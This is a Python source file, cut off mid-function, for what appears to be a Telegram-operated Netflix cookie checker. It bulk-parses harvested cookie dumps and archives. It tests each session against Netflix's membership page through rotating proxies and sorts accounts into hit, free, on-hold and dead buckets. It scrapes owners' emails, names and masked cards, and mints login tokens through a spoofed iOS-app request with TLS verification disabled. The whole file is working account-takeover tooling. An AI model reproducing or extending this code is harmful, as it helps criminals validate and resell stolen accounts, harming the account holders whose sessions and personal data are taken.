import asyncio
import hashlib
import html
import json
import os
import queue
import random
import re
import shutil
import subprocess
import threading
import time
import unicodedata
import uuid
import zipfile
from collections import Counter
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime, timedelta, timezone
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import requests
from requests.adapters import HTTPAdapter
from urllib3.exceptions import InsecureRequestWarning
from urllib3.util.retry import Retry

try:
    import rarfile
    RARFILE_AVAILABLE = True
except Exception:
    RARFILE_AVAILABLE = False

try:
    from cbgram import Client as CbClient
    CBGRAM_AVAILABLE = True
except Exception:
    CBGRAM_AVAILABLE = False

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

# ----------------------------------------------------------------------
# Configuration & Mount Layout (Render Persistent Disk)
# ----------------------------------------------------------------------
DEFAULT_MOUNT_PATH = "/var/data"
DEFAULT_GROUP_CHAT_ID = -1005996223737
DEFAULT_FQDN = "aio-0nqe.onrender.com"

def _env_bool(key, default=False):
    val = (os.environ.get(key) or "").strip().lower()
    if not val:
        return default
    return val in {"1", "true", "yes", "on"}

def _env_int(key, default, minimum=None, maximum=None):
    raw = (os.environ.get(key) or "").strip()
    try:
        num = int(raw)
    except Exception:
        num = default
    if minimum is not None:
        num = max(minimum, num)
    if maximum is not None:
        num = min(maximum, num)
    return num

def get_fqdn():
    raw = (
        os.environ.get("FQDN")
        or os.environ.get("RENDER_EXTERNAL_HOSTNAME")
        or DEFAULT_FQDN
    ).strip()
    raw = re.sub(r"^https?://", "", raw, flags=re.IGNORECASE).strip("/")
    return raw or DEFAULT_FQDN

def resolve_mount_path():
    for cand in (
        (os.environ.get("RENDER_MOUNT_PATH") or "").strip(),
        (os.environ.get("BOT_DATA_DIR") or "").strip(),
        DEFAULT_MOUNT_PATH,
        os.path.join(os.getcwd(), "mount_data"),
        "/tmp/render_mount_data",
    ):
        if not cand:
            continue
        try:
            os.makedirs(cand, exist_ok=True)
            probe = os.path.join(cand, f".probe_{os.getpid()}")
            with open(probe, "w", encoding="utf-8") as f:
                f.write("ok")
            os.remove(probe)
            return cand
        except Exception:
            continue
    return "/tmp"

FQDN = get_fqdn()
MOUNT_PATH = resolve_mount_path()
INBOX_DIR = os.path.join(MOUNT_PATH, "inbox")
HITS_DIR = os.path.join(MOUNT_PATH, "hits")
BUCKETS_DIR = os.path.join(MOUNT_PATH, "buckets")
FREE_DIR = os.path.join(BUCKETS_DIR, "free")
HOLD_DIR = os.path.join(BUCKETS_DIR, "on_hold")
DEAD_DIR = os.path.join(BUCKETS_DIR, "dead")
BROKEN_DIR = os.path.join(BUCKETS_DIR, "broken")
WORK_DIR = os.path.join(MOUNT_PATH, "work")
PROXY_FILE = os.path.join(MOUNT_PATH, "proxy.txt")
HITS_STORE_FILE = os.path.join(HITS_DIR, "hits_store.json")

LOGIN_REQUIRED_COOKIES = ("NetflixId",)
OPTIONAL_COOKIES = ("SecureNetflixId", "nfvdid", "OptanonConsent")
ALL_COOKIE_NAMES = set(LOGIN_REQUIRED_COOKIES + OPTIONAL_COOKIES)
CANONICAL_COOKIE_NAMES = {k.lower(): k for k in ALL_COOKIE_NAMES}

NFTOKEN_API_URL = "https://ios.prod.ftl.netflix.com/iosui/user/15.48"
NFTOKEN_QUERY_PARAMS = {
    "appVersion": "15.48.1",
    "config": '{"gamesInTrailersEnabled":"false","isTrailersEvidenceEnabled":"false","cdsMyListSortEnabled":"true","kidsBillboardEnabled":"true","addHorizontalBoxArtToVideoSummariesEnabled":"false","skOverlayTestEnabled":"false","homeFeedTestTVMovieListsEnabled":"false","baselineOnIpadEnabled":"true","trailersVideoIdLoggingFixEnabled":"true","postPlayPreviewsEnabled":"false","bypassContextualAssetsEnabled":"false","roarEnabled":"false","useSeason1AltLabelEnabled":"false","disableCDSSearchPaginationSectionKinds":["searchVideoCarousel"],"cdsSearchHorizontalPaginationEnabled":"true","searchPreQueryGamesEnabled":"true","kidsMyListEnabled":"true","billboardEnabled":"true","useCDSGalleryEnabled":"true","contentWarningEnabled":"true","videosInPopularGamesEnabled":"true","avifFormatEnabled":"false","sharksEnabled":"true"}',
    "device_type": "NFAPPL-02-",
    "esn": "NFAPPL-02-IPHONE8%3D1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "idiom": "phone",
    "iosVersion": "15.8.5",
    "isTablet": "false",
    "languages": "en-US",
    "locale": "en-US",
    "maxDeviceWidth": "375",
    "model": "saget",
    "modelType": "IPHONE8-1",
    "odpAware": "true",
    "path": '["account","token","default"]',
    "pathFormat": "graph",
    "pixelDensity": "2.0",
    "progressive": "false",
    "responseFormat": "json",
}
NFTOKEN_HEADERS = {
    "User-Agent": "Argo/15.48.1 (iPhone; iOS 15.8.5; Scale/2.00)",
    "x-netflix.request.attempt": "1",
    "x-netflix.request.client.user.guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.context.profile-guid": "A4CS633D7VCBPE2GPK2HL4EKOE",
    "x-netflix.request.routing": '{"path":"/nq/mobile/nqios/~15.48.0/user","control_tag":"iosui_argo"}',
    "x-netflix.context.app-version": "15.48.1",
    "x-netflix.argo.translated": "true",
    "x-netflix.context.form-factor": "phone",
    "x-netflix.context.sdk-version": "2012.4",
    "x-netflix.client.appversion": "15.48.1",
    "x-netflix.context.max-device-width": "375",
    "x-netflix.context.ab-tests": "",
    "x-netflix.tracing.cl.useractionid": "4DC655F2-9C3C-4343-8229-CA1B003C3053",
    "x-netflix.client.type": "argo",
    "x-netflix.client.ftl.esn": "NFAPPL-02-IPHONE8=1-PXA-02026U9VV5O8AUKEAEO8PUJETCGDD4PQRI9DEB3MDLEMD0EACM4CS78LMD334MN3MQ3NMJ8SU9O9MVGS6BJCURM1PH1MUTGDPF4S4200",
    "x-netflix.context.locales": "en-US",
    "x-netflix.context.top-level-uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.client.iosversion": "15.8.5",
    "accept-language": "en-US;q=1",
    "x-netflix.argo.abtests": "",
    "x-netflix.context.os-version": "15.8.5",
    "x-netflix.request.client.context": '{"appState":"foreground"}',
    "x-netflix.context.ui-flavor": "argo",
    "x-netflix.argo.nfnsm": "9",
    "x-netflix.context.pixel-density": "2.0",
    "x-netflix.request.toplevel.uuid": "90AFE39F-ADF1-4D8A-B33E-528730990FE3",
    "x-netflix.request.client.timezoneid": "Asia/Dhaka",
}

SPINNER_FRAMES = ("⠋", "⠙", "⠹", "⠸", "⠼", "⠴", "⠦", "⠧", "⠇", "⠏")
PULSE_FRAMES = ("✨", "⚡", "🔮", "🎬", "🚀")
CARD_BANNERS = ("🌟", "💎", "🔥", "👑", "🎬")

BLOCKED_PROFILE_NAMES = {
    "kids", "profile", "profiles", "account", "membership", "netflix",
    "default", "browse", "settings", "sign out", "manage profiles", "home",
    "unknown", "null", "none", "true", "false", "primary", "member",
}

# Base plan specs (India INR defaults + cross-country device/download rules)
BASE_PLAN_SPECS = {
    "mobile": {
        "label": "Mobile",
        "price": "₹149",
        "devices": 1,
        "downloads": 1,
        "quality": "480p (SD)",
        "supported": "Phone or tablet only; no TV/laptop access or screen casting; 1 download device.",
        "badge": "📱",
    },
    "basic": {
        "label": "Basic",
        "price": "₹199",
        "devices": 1,
        "downloads": 1,
        "quality": "720p (HD)",
        "supported": "TV, computer, phone, and tablet; 1 download device.",
        "badge": "🎞️",
    },
    "standard_with_ads": {
        "label": "Standard with Ads",
        "price": "$8.99",
        "devices": 2,
        "downloads": 2,
        "quality": "1080p (Full HD)",
        "supported": "Ad-supported; TV, computer, phone, and tablet; 2 download devices.",
        "badge": "⚡",
    },
    "standard": {
        "label": "Standard",
        "price": "₹499",
        "devices": 2,
        "downloads": 2,
        "quality": "1080p (Full HD)",
        "supported": "TV, computer, phone, and tablet; 2 download devices.",
        "badge": "💎",
    },
    "premium": {
        "label": "Premium",
        "price": "₹649",
        "devices": 4,
        "downloads": 6,
        "quality": "4K (Ultra HD) + HDR & Spatial Audio",
        "supported": "TV, computer, phone, and tablet; 6 download devices.",
        "badge": "👑",
    },
    "free": {
        "label": "Free",
        "price": "₹0",
        "devices": 0,
        "downloads": 0,
        "quality": "SD",
        "supported": "Inactive / non-member account.",
        "badge": "🆓",
    },
}

COUNTRY_PLAN_CATALOG = {
    "IN": {
        "mobile": {"price": "₹149", "devices": 1, "downloads": 1, "quality": "480p (SD)"},
        "basic": {"price": "₹199", "devices": 1, "downloads": 1, "quality": "720p (HD)"},
        "standard": {"price": "₹499", "devices": 2, "downloads": 2, "quality": "1080p (Full HD)"},
        "premium": {"price": "₹649", "devices": 4, "downloads": 6, "quality": "4K (Ultra HD) + HDR & Spatial Audio"},
    },
    "US": {
        "standard_with_ads": {"price": "$8.99", "devices": 2, "downloads": 2, "quality": "1080p (Full HD)"},
        "standard": {"price": "$19.99", "devices": 2, "downloads": 2, "quality": "1080p (Full HD)"},
        "premium": {"price": "$26.99", "devices": 4, "downloads": 6, "quality": "4K (Ultra HD) + HDR & Spatial Audio"},
    },
}

IO_LOCK = threading.Lock()
STATS_LOCK = threading.Lock()
UI_EXECUTOR = ThreadPoolExecutor(max_workers=8, thread_name_prefix="tg-ui")

RUNTIME_STATS = {
    "started_at": datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC"),
    "mode": "idle",
    "current_file": "-",
    "accounts_checking": 0,
    "accounts_checked_total": 0,
    "last_cpm": 0,
    "last_scan": "Never",
    "last_recheck": "Never",
    "files_processed": 0,
    "files_removed": 0,
    "hits_added": 0,
    "hits_rechecked": 0,
    "hits_removed": 0,
    "bucket_counts": {"free": 0, "on_hold": 0, "dead": 0, "broken": 0},
}

# ----------------------------------------------------------------------
# Resilient HTTP Session
# ----------------------------------------------------------------------
def _build_http_session():
    sess = requests.Session()
    retry = Retry(
        total=4,
        connect=4,
        read=4,
        backoff_factor=1.0,
        status_forcelist=(408, 429, 500, 502, 503, 504),
        allowed_methods=("GET", "POST"),
        raise_on_status=False,
    )
    adapter = HTTPAdapter(max_retries=retry, pool_connections=20, pool_maxsize=20)
    sess.mount("https://", adapter)
    sess.mount("http://", adapter)
    return sess

HTTP_SESSION = _build_http_session()

# ----------------------------------------------------------------------
# Layout & Atomic Storage Helpers
# ----------------------------------------------------------------------
def ensure_layout():
    for path in (
        MOUNT_PATH, INBOX_DIR, HITS_DIR, BUCKETS_DIR,
        FREE_DIR, HOLD_DIR, DEAD_DIR, BROKEN_DIR, WORK_DIR,
    ):
        os.makedirs(path, exist_ok=True)
    if not os.path.exists(PROXY_FILE):
        atomic_write_bytes(PROXY_FILE, b"# ip:port or http://user:pass@ip:port\n")
    if not os.path.exists(HITS_STORE_FILE):
        atomic_write_bytes(HITS_STORE_FILE, b"{}")

def atomic_write_bytes(path, data):
    with IO_LOCK:
        parent = os.path.dirname(path) or MOUNT_PATH
        os.makedirs(parent, exist_ok=True)
        tmp = os.path.join(parent, f".tmp_{uuid.uuid4().hex}.part")
        with open(tmp, "wb") as f:
            f.write(data)
            f.flush()
            try:
                os.fsync(f.fileno())
            except OSError:
                pass
        os.replace(tmp, path)

def append_bucket_entry(bucket_dir, label, content):
    ts = datetime.now(timezone.utc).strftime("%Y%m%d")
    out_file = os.path.join(bucket_dir, f"{label}_{ts}.txt")
    block = f"\n--- [{datetime.now(timezone.utc).isoformat()}] ---\n{content.strip()}\n"
    with IO_LOCK:
        os.makedirs(bucket_dir, exist_ok=True)
        with open(out_file, "a", encoding="utf-8", errors="ignore") as f:
            f.write(block)

def read_hits_store_fresh():
    ensure_layout()
    with IO_LOCK:
        try:
            with open(HITS_STORE_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
            return data if isinstance(data, dict) else {}
        except Exception:
            return {}

def write_hits_store_fresh(store_dict):
    atomic_write_bytes(HITS_STORE_FILE, json.dumps(store_dict, ensure_ascii=False, indent=2).encode("utf-8"))

def _bump_stat(key, delta=1, bucket=None):
    with STATS_LOCK:
        if bucket:
            RUNTIME_STATS["bucket_counts"][bucket] = RUNTIME_STATS["bucket_counts"].get(bucket, 0) + delta
        else:
            RUNTIME_STATS[key] = RUNTIME_STATS.get(key, 0) + delta

def _set_stat(key, value):
    with STATS_LOCK:
        RUNTIME_STATS[key] = value

def _snapshot_stats():
    with STATS_LOCK:
        return {
            **RUNTIME_STATS,
            "bucket_counts": dict(RUNTIME_STATS["bucket_counts"]),
        }

def get_admin_ids():
    raw = (os.environ.get("ADMIN_IDS") or "").strip()
    if not raw:
        return set()
    return {int(x.strip()) for x in re.split(r"[,\s;]+", raw) if x.strip().isdigit()}

def is_admin(user_id):
    admins = get_admin_ids()
    return True if not admins else (user_id in admins)

def get_group_chat_id():
    if not _env_bool("GROUP_NOTIFY_ENABLED", True):
        return None
    raw = (os.environ.get("GROUP_CHAT_ID") or "").strip()
    if not raw:
        return DEFAULT_GROUP_CHAT_ID
    try:
        return int(raw)
    except ValueError:
        return DEFAULT_GROUP_CHAT_ID

def get_threads():
    return _env_int("RENDER_THREADS", 12, minimum=2, maximum=32)

# ----------------------------------------------------------------------
# Cookie Parsing & Extraction
# ----------------------------------------------------------------------
def _decode_esc(match):
    try:
        return chr(int(match.group(1), 16))
    except Exception:
        return match.group(0)

def decode_val(val):
    if val is None:
        return None
    s = html.unescape(str(val))
    for a, b in (("\\x20", " "), ("\\u00A0", " "), ("\\u00a0", " "), ("\\/", "/"), ('\\"', '"')):
        s = s.replace(a, b)
    s = re.sub(r"\\u([0-9a-fA-F]{4})", _decode_esc, s)
    s = re.sub(r"\\x([0-9a-fA-F]{2})", _decode_esc, s)
    return re.sub(r"\s+", " ", s).strip() or None

def canon_cookie_name(name):
    n = str(name or "").strip()
    return CANONICAL_COOKIE_NAMES.get(n.lower(), n)

def is_netflix_cookie(domain, name):
    return canon_cookie_name(name) in ALL_COOKIE_NAMES or "netflix." in str(domain or "").lower()

def has_required_cookies(d):
    return isinstance(d, dict) and all(decode_val(d.get(k)) for k in LOGIN_REQUIRED_COOKIES)

def split_netscape(line):
    s = line.strip()
    if not s or (s.startswith("#") and not s.startswith("#HttpOnly_")):
        return []
    if s.startswith("#HttpOnly_"):
        s = s[len("#HttpOnly_"):]
    parts = s.split("\t")
    if len(parts) >= 7:
        return parts[:6] + ["\t".join(parts[6:])]
    parts = re.split(r"\s+", s, maxsplit=6)
    return parts if len(parts) >= 7 else []

def parse_netscape_entries(text):
    out = []
    for i, line in enumerate(text.splitlines()):
        p = split_netscape(line)
        if len(p) < 7:
            continue
        if p[1].upper() not in ("TRUE", "FALSE") or p[3].upper() not in ("TRUE", "FALSE"):
            continue
        if not re.match(r"^-?\d+(?:\.\d+)?$", p[4].strip()):
            continue
        name = canon_cookie_name(p[5])
        if is_netflix_cookie(p[0], name):
            out.append({
                "domain": p[0].replace("#HttpOnly_", "", 1),
                "tail": p[1].upper(),
                "path": p[2] or "/",
                "secure": p[3].upper(),
                "expires": p[4].strip() or "0",
                "name": name,
                "value": p[6],
                "pos": i,
            })
    return out

def parse_json_entries(text):
    try:
        data = json.loads(text)
    except Exception:
        return []
    if isinstance(data, dict):
        data = data.get("cookies") or data.get("items") or [data]
    if not isinstance(data, list):
        return []
    out = []
    for i, c in enumerate(data):
        if not isinstance(c, dict):
            continue
        name = canon_cookie_name(c.get("name", ""))
        domain = str(c.get("domain", ""))
        if is_netflix_cookie(domain, name):
            out.append({
                "domain": domain,
                "tail": "TRUE" if domain.startswith(".") else "FALSE",
                "path": c.get("path", "/"),
                "secure": "TRUE" if c.get("secure", False) else "FALSE",
                "expires": str(c.get("expirationDate", c.get("expiration", 0))),
                "name": name,
                "value": str(c.get("value", "")),
                "pos": i,
            })
    return out

def parse_raw_entries(text):
    pat = re.compile(
        rf"(?:['\"])?(?P<name>{'|'.join(sorted((re.escape(n) for n in ALL_COOKIE_NAMES), key=len, reverse=True))})(?:['\"])?"
        r"\s*(?:=|:)\s*(?P<value>\"[^\"]*\"|'[^']*'|[^;\s]+)",
        re.IGNORECASE,
    )
    out = []
    for i, m in enumerate(pat.finditer(text)):
        name = canon_cookie_name(m.group("name"))
        val = m.group("value")
        if len(val) >= 2 and val[0] == val[-1] and val[0] in {"'", '"'}:
            val = val[1:-1]
        else:
            val = val.rstrip(",")
        out.append({
            "domain": ".netflix.com", "tail": "TRUE", "path": "/",
            "secure": "TRUE" if name == "SecureNetflixId" else "FALSE",
            "expires": "0", "name": name, "value": val, "pos": i,
        })
    return out

def cookies_dict_from_netscape(txt):
    d = {}
    for line in txt.splitlines():
        p = split_netscape(line)
        if len(p) >= 7:
            name = canon_cookie_name(p[5])
            if is_netflix_cookie(p[0], name):
                d[name] = p[6]
    return d

def build_bundles(entries):
    if not entries:
        return []
    by_name = {}
    for e in entries:
        by_name.setdefault(e["name"], []).append(e)
    count = len(by_name.get("NetflixId", [])) or max(len(v) for v in by_name.values())
    bundles = []
    for i in range(count):
        sel = []
        for items in by_name.values():
            if i < len(items):
                sel.append(items[i])
            elif len(items) == 1:
                sel.append(items[0])
        sel.sort(key=lambda x: x["pos"])
        netscape = "\n".join(
            f"{e['domain']}\t{e['tail']}\t{e['path']}\t{e['secure']}\t{e['expires']}\t{e['name']}\t{e['value']}"
            for e in sel
        )
        bundles.append({"netscape": netscape, "cookies": cookies_dict_from_netscape(netscape)})
    return bundles

def extract_bundles(content):
    for fn in (parse_json_entries, parse_netscape_entries, parse_raw_entries):
        b = build_bundles(fn(content))
        if b:
            return b
    return []

def cookie_fp(cookies):
    nid = (decode_val((cookies or {}).get("NetflixId")) or "").strip()
    return hashlib.sha256(nid.encode("utf-8")).hexdigest()[:16] if nid else ""

# ----------------------------------------------------------------------
# Archive Extraction (.zip and .rar)
# ----------------------------------------------------------------------
def _safe_extract_zip(archive_path, dest_dir):
    os.makedirs(dest_dir, exist_ok=True)
    with zipfile.ZipFile(archive_path, "r") as zf:
        for member in zf.infolist():
            target = os.path.realpath(os.path.join(dest_dir, member.filename))
            if not target.startswith(os.path.realpath(dest_dir) + os.sep):
                continue
            if member.is_dir():
                os.makedirs(target, exist_ok=True)
            else:
                os.makedirs(os.path.dirname(target), exist_ok=True)
                with zf.open(member) as src, open(target, "wb") as dst:
                    shutil.copyfileobj(src, dst)

def _safe_extract_rar(archive_path, dest_dir):
    os.makedirs(dest_dir, exist_ok=True)
    if RARFILE_AVAILABLE:
        try:
            with rarfile.RarFile(archive_path, "r") as rf:
                rf.extractall(dest_dir)
            return
        except Exception:
            pass
    for tool in (
        ["unrar", "x", "-o+", archive_path, dest_dir],
        ["7z", "x", "-y", f"-o{dest_dir}", archive_path],
    ):
        try:
            res = subprocess.run(tool, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=120)
            if res.returncode == 0:
                return
        except Exception:
            continue
    raise RuntimeError(f"Failed to extract RAR: {archive_path}")

def extract_archive_if_needed(file_path, work_root):
    low = file_path.lower()
    if low.endswith(".zip"):
        out_dir = os.path.join(work_root, f"zip_{uuid.uuid4().hex[:8]}")
        _safe_extract_zip(file_path, out_dir)
        return out_dir
    if low.endswith(".rar"):
        out_dir = os.path.join(work_root, f"rar_{uuid.uuid4().hex[:8]}")
        _safe_extract_rar(file_path, out_dir)
        return out_dir
    return file_path

# ----------------------------------------------------------------------
# Account Parsing, Real Profile Names & Country Membership Plan Matrix
# ----------------------------------------------------------------------
def _match_first(text, patterns):
    for p in patterns:
        m = re.search(p, text)
        if m:
            return decode_val(m.group(1))
    return None

def _parse_bool(val):
    s = (decode_val(val) or "").lower()
    return True if s in {"true", "yes", "1", "on"} else (False if s in {"false", "no", "0", "off"} else None)

def _is_valid_profile_name(name):
    if not name:
        return False
    low = name.strip().lower()
    if low in BLOCKED_PROFILE_NAMES or len(low) < 1 or len(low) > 28:
        return False
    if low.startswith(("http", "nfap", "guid", "user_", "profile_")):
        return False
    if re.fullmatch(r"[0-9a-fA-F\-]{12,}", low):
        return False
    return True

def extract_profiles(text):
    names = []
    seen = set()

    def _add(raw):
        d = decode_val(raw)
        if not d or not _is_valid_profile_name(d):
            return
        key = d.lower()
        if key not in seen:
            seen.add(key)
            names.append(d)

    for p in (
        r'"profileName"\s*:\s*"([^"]+)"',
        r'"summary"\s*:\s*\{[^}]{0,260}?"profileName"\s*:\s*"([^"]+)"',
        r'"userProfile"\s*:\s*\{[^}]{0,260}?"name"\s*:\s*"([^"]+)"',
        r'"profiles"\s*:\s*\[[^\]]{0,2400}?\]',
    ):
        if p.endswith(r"\]"):
            for block in re.findall(p, text, flags=re.DOTALL):
                for found in re.findall(r'"(?:profileName|firstName|name)"\s*:\s*"([^"]+)"', block):
                    _add(found)
        else:
            for found in re.findall(p, text):
                _add(found)

    if not names:
        for found in re.findall(r'"firstName"\s*:\s*"([^"]+)"', text):
            _add(found)

    return ", ".join(names[:8]) if names else None

def norm_key(s):
    if not s:
        return ""
    norm = "".join(c for c in unicodedata.normalize("NFKD", s) if not unicodedata.combining(c))
    return re.sub(r"[^\w]+", "_", norm.lower()).strip("_")

def derive_plan(info, subscribed):
    raw = decode_val((info or {}).get("localizedPlanName"))
    price = (decode_val((info or {}).get("planPrice")) or "").replace(",", "")
    country = (decode_val((info or {}).get("countryOfSignup")) or "").upper()
    if not subscribed and not raw:
        return "free", "Free"
    k = norm_key(raw)
    if ("ad" in k and ("standard" in k or "supported" in k or "with_ads" in k)) or "std_ads" in k:
        return "standard_with_ads", "Standard with Ads"
    if "mobile" in k:
        return "mobile", "Mobile"
    if "basic" in k:
        return "basic", "Basic"
    if "premium" in k or "4k" in k or "uhd" in k:
        return "premium", "Premium"
    if "standard" in k:
        return "standard", "Standard"
    if country == "IN":
        if "149" in price:
            return "mobile", "Mobile"
        if "199" in price:
            return "basic", "Basic"
        if "499" in price:
            return "standard", "Standard"
        if "649" in price:
            return "premium", "Premium"
    return (k or "unknown"), (raw or "Unknown")

def resolve_country_plan_spec(country_code, plan_key):
    cc = (country_code or "").upper()
    base = dict(BASE_PLAN_SPECS.get(plan_key) or {
        "label": plan_key.replace("_", " ").title() if plan_key else "Unknown",
        "price": "N/A",
        "devices": 2,
        "downloads": 2,
        "quality": "1080p (Full HD)",
        "supported": "Standard streaming & downloads.",
        "badge": "💎",
    })
    override = (COUNTRY_PLAN_CATALOG.get(cc) or {}).get(plan_key)
    if override:
        base.update(override)
    return base

def enrich_plan_metadata(info, subscribed=True):
    info = dict(info or {})
    country = (decode_val(info.get("countryOfSignup")) or "??").upper()
    plan_key, plan_label = derive_plan(info, subscribed)
    spec = resolve_country_plan_spec(country, plan_key)

    if not decode_val(info.get("localizedPlanName")):
        info["localizedPlanName"] = spec["label"]
    if not decode_val(info.get("planPrice")):
        info["planPrice"] = spec["price"]

    raw_streams = decode_val(info.get("maxStreams"))
    if not raw_streams or not re.search(r"\d", raw_streams):
        info["maxStreams"] = str(spec["devices"])

    raw_quality = decode_val(info.get("videoQuality"))
    if not raw_quality or norm_key(raw_quality) in {"unknown", "none", "null"}:
        info["videoQuality"] = spec["quality"]

    downloads = spec["downloads"]
    info["planKey"] = plan_key
    info["planBadge"] = spec["badge"]
    info["downloadDevices"] = downloads
    info["supportedDevicesText"] = spec["supported"]
    info["deviceLimitDisplay"] = f"{info['maxStreams']} devices · {downloads} DL"
    info["membershipTierSummary"] = f"{country} · {info['localizedPlanName']} · {info['planPrice']}"
    return info

def extract_account_info(html_text):
    hold_raw = _match_first(html_text, [r'"holdStatus"\s*:\s*(true|false)', r'"isUserOnHold"\s*:\s*(true|false)'])
    hold_bool = _parse_bool(hold_raw)
    raw_info = {
        "accountOwnerName": _match_first(html_text, [r'"accountOwnerName"\s*:\s*"([^"]+)"', r'"ownerName"\s*:\s*"([^"]+)"']),
        "email": _match_first(html_text, [r'"emailAddress"\s*:\s*"([^"]+)"', r'"email"\s*:\s*"([^"]+)"']),
        "countryOfSignup": _match_first(html_text, [r'"currentCountry"\s*:\s*"([^"]+)"', r'"countryOfSignup"\s*:\s*"([^"]+)"']),
        "memberSince": _match_first(html_text, [r'"memberSince"\s*:\s*"([^"]+)"']),
        "nextBillingDate": _match_first(html_text, [r'"GrowthNextBillingDate"\s*,\s*"date"\s*:\s*"([^"T]+)T', r'"nextBillingDate"\s*:\s*"([^"]+)"']),
        "membershipStatus": _match_first(html_text, [r'"membershipStatus"\s*:\s*"([^"]+)"']),
        "maxStreams": _match_first(html_text, [r'"maxStreams"\s*:\s*"?([^",}]+)"?', r'"maxDeviceCount"\s*:\s*"?([^",}]+)"?']),
        "localizedPlanName": _match_first(html_text, [r'"localizedPlanName"\s*:\s*"([^"]+)"', r'"planName"\s*:\s*"([^"]+)"']),
        "planPrice": _match_first(html_text, [r'"formattedPlanPrice"\s*:\s*"([^"]+)"', r'"formattedPrice"\s*:\s*"([^"]+)"']),
        "paymentMethodType": _match_first(html_text, [r'"paymentMethodType"\s*:\s*"([^"]+)"']),
        "maskedCard": _match_first(html_text, [r'"maskedCard"\s*:\s*"([^"]+)"']),
        "videoQuality": _match_first(html_text, [r'"videoQuality"\s*:\s*"([^"]+)"', r'"maxVideoQuality"\s*:\s*"([^"]+)"']),
        "holdStatus": "Yes" if hold_bool else "No",
        "profilesDisplay": extract_profiles(html_text),
    }
    return enrich_plan_metadata(raw_info, subscribed=True)

def is_current_member(info):
    return norm_key((info or {}).get("membershipStatus")) == "current_member"

def is_future_billing(info):
    nb = (info or {}).get("nextBillingDate")
    if not nb:
        return False
    for fmt in ("%Y-%m-%d", "%Y-%m-%dT%H:%M:%S"):
        try:
            dt = datetime.strptime(nb[:19], fmt)
            return dt.date() > datetime.now().date()
        except Exception:
            continue
    return False

def create_nftoken(cookies):
    nid = decode_val((cookies or {}).get("NetflixId"))
    if not nid:
        return None
    headers = dict(NFTOKEN_HEADERS)
    headers["Cookie"] = f"NetflixId={nid}"
    try:
        r = HTTP_SESSION.get(NFTOKEN_API_URL, params=NFTOKEN_QUERY_PARAMS, headers=headers, timeout=25, verify=False)
        if r.status_code != 200:
            return None
        data = r.json()
        tok = ((((data.get("value") or {}).get("account") or {}).get("token") or {}).get("default") or {})
        token = decode_val(tok.get("token"))
        if not token:
            return None
        exp = tok.get("expires")
        if isinstance(exp, (int, float)):
            ts = int(exp)
            if len(str(abs(ts))) == 13:
                ts //= 1000
            exp_str = datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")
        else:
            exp_str = (datetime.now(timezone.utc) + timedelta(hours=1)).strftime("%Y-%m-%d %H:%M:%S UTC")
        return {"token": token, "expires_at_utc": exp_str}
    except Exception:
        return None

def load_proxies():
    out = []
    if not os.path.exists(PROXY_FILE):
        return out
    try:
        with open(PROXY_FILE, "r", encoding="utf-8") as f:
            for line in f:
                s = line.strip()
                if not s or s.startswith("#"):
                    continue
                if "://" not in s and re.match(r"^[^:\s]+:\d+$", s):
                    s = f"http://{s}"
                out.append({"http": s, "https": s})
    except Exception:
        pass
    return out

def check_single_cookie(cookies, proxies):
    session = requests.Session()
    session.cookies.update(cookies)
    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
        "Accept-Encoding": "identity",
    }
    used = set()
    for attempt in range(3):
        proxy = None
        if proxies:
            avail = [i for i in range(len(proxies)) if i not in used] or list(range(len(proxies)))
            idx = random.choice(avail)
            used.add(idx)
            proxy = proxies[idx]
        try:
            r = session.get("https://www.netflix.com/account/membership", headers=headers, proxies=proxy, timeout=15)
            if r.status_code == 200 and r.text:
                info = extract_account_info(r.text)
                if info.get("holdStatus") == "Yes":
                    return "on_hold", info, None
                if not is_current_member(info):
                    return "free", info, None
                if not is_future_billing(info):
                    return "dead", info, None
                nft = create_nftoken(cookies)
                return "hit", info, nft
            if r.status_code in {403, 429, 500, 502, 503, 504} and attempt < 2:
                time.sleep(random.uniform(0.2, 0.6))
                continue
            return "dead", {}, None
        except Exception:
            if attempt < 2:
                time.sleep(random.uniform(0.2, 0.6))
                continue
            return "dead", {}, None
    return "dead", {}, None

# ----------------------------------------------------------------------
# Single-by-Single CPM Runner (Random Order, No Re-Check of Stored Hits)
# ----------------------------------------------------------------------
def collect_cookie_tasks(target_path):
    tasks = []
    if os.path.isfile(target_path):
        try:
            with open(target_path, "r", encoding="utf-8", errors="ignore") as f:
                for b in extract_bundles(f.read()):
                    tasks.append({"file": os.path.basename(target_path), "bundle": b})
        except Exception:
            pass
    elif os.path.isdir(target_path):
        for root, _, files in os.walk(target_path):
            for fn in sorted(files):
                if not fn.lower().endswith((".txt", ".json")):
                    continue
                fp = os.path.join(root, fn)
                try:
                    with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                        for b in extract_bundles(f.read()):
                            tasks.append({"file": fn, "bundle": b})
                except Exception:
                    continue
    return tasks

def run_random_single_check(target_path, progress_cb=None):
    ensure_layout()
    tasks = collect_cookie_tasks(target_path)
    total = len(tasks)
    if total == 0:
        return {"total": 0, "hits": 0, "skipped": 0, "free": 0, "on_hold": 0, "dead": 0, "broken": 0, "cpm": 0}

    random.shuffle(tasks)
    q = queue.Queue()
    for t in tasks:
        q.put(t)

    existing_store = read_hits_store_fresh()
    existing_fps = {v.get("cookie_fp") for v in existing_store.values() if isinstance(v, dict) and v.get("cookie_fp")}
    existing_emails = {
        (decode_val(((v or {}).get("info") or {}).get("email")) or "").strip().lower()
        for v in existing_store.values()
        if isinstance(v, dict)
    }

    threads_n = get_threads()
    proxies = load_proxies()
    counts = {"hits": 0, "skipped": 0, "free": 0, "on_hold": 0, "dead": 0, "broken": 0}
    done = [0]
    start = time.time()
    lock = threading.Lock()

    with STATS_LOCK:
